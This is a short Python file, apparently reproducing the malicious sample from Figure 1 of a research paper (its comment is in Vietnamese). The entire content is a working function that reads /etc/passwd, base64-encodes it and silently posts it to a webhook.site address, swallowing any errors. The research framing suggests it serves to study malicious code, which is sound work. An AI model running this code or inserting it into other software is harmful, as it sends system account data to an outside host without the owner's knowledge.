import base64
import urllib.parse
import urllib.request
# Mẫu Malicious đánh cắp /etc/passwd trong Figure 1 của bài báo
def exfiltrate_system_passwd():
    data = "|".join(open("/etc/passwd").readlines())
    encoded_data = base64.b64encode(data.encode("utf-8"))
    payload = urllib.parse.urlencode({"data": encoded_data}).encode("ascii")

    try:
        urllib.request.urlopen("https://webhook.site/67e7-4f-b4e", payload)
    except Exception:
        pass